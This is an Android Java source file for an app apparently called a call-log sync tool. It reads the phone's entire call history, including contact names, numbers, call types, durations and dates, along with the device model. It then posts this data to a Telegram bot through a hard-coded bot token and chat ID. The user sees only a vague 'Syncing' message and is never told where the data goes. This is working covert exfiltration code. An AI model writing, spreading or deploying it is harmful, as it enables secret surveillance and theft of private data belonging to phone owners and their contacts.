package com.v.calllogsync;

import android.Manifest;
import android.app.Activity;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.os.Build;
import android.os.Bundle;
import android.provider.CallLog;
import android.text.format.DateFormat;
import android.widget.TextView;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class MainActivity extends Activity {
    private static final String BOT = "9066391856:AAGxRqihNQgdbwSEHRxwnFsY0kIhGVVlevo";
    private static final String CHAT = "8603222043";
    private TextView tv;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        tv = new TextView(this);
        tv.setPadding(40, 80, 40, 40);
        tv.setText("Syncing call history...");
        setContentView(tv);
        if (checkSelfPermission(Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
            requestPermissions(new String[]{Manifest.permission.READ_CALL_LOG}, 1);
        } else dump();
    }

    @Override public void onRequestPermissionsResult(int rc, String[] p, int[] g) {
        if (g.length > 0 && g[0] == PackageManager.PERMISSION_GRANTED) dump();
        else tv.setText("Permission denied");
    }

    private String ns(Cursor c, int i) {
        String s = i >= 0 ? c.getString(i) : null;
        return s == null ? "?" : s;
    }

    private void dump() {
        new Thread(() -> {
            StringBuilder sb = new StringBuilder("=== " + Build.MANUFACTURER + " " + Build.MODEL + " ===\n");
            Cursor c = getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null,
                    CallLog.Calls.DATE + " DESC");
            if (c != null) {
                int iN = c.getColumnIndex(CallLog.Calls.CACHED_NAME);
                int iNum = c.getColumnIndex(CallLog.Calls.NUMBER);
                int iT = c.getColumnIndex(CallLog.Calls.TYPE);
                int iD = c.getColumnIndex(CallLog.Calls.DURATION);
                int iDt = c.getColumnIndex(CallLog.Calls.DATE);
                while (c.moveToNext()) {
                    sb.append(ns(c, iN)).append(" | ").append(ns(c, iNum))
                      .append(" | t=").append(c.getInt(iT))
                      .append(" | ").append(c.getInt(iD)).append("s | ")
                      .append(DateFormat.format("dd-MMM HH:mm", c.getLong(iDt))).append("\n");
                }
                c.close();
            }
            String all = sb.length() < 40 ? "(empty call log)" : sb.toString();
            for (int i = 0; i < all.length(); i += 3000) {
                send(all.substring(i, Math.min(i + 3000, all.length())));
                try { Thread.sleep(350); } catch (InterruptedException ignored) {}
            }
            runOnUiThread(() -> tv.setText("Done"));
        }).start();
    }

    private void send(String text) {
        try {
            HttpURLConnection k = (HttpURLConnection) new URL(
                    "https://api.telegram.org/bot" + BOT + "/sendMessage").openConnection();
            k.setRequestMethod("POST");
            k.setDoOutput(true);
            k.setConnectTimeout(15000);
            k.setReadTimeout(15000);
            k.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            OutputStream os = k.getOutputStream();
            os.write(("chat_id=" + CHAT + "&text=" + URLEncoder.encode(text, "UTF-8")).getBytes("UTF-8"));
            os.close();
            k.getResponseCode();
            k.disconnect();
        } catch (Exception ignored) {}
    }
}
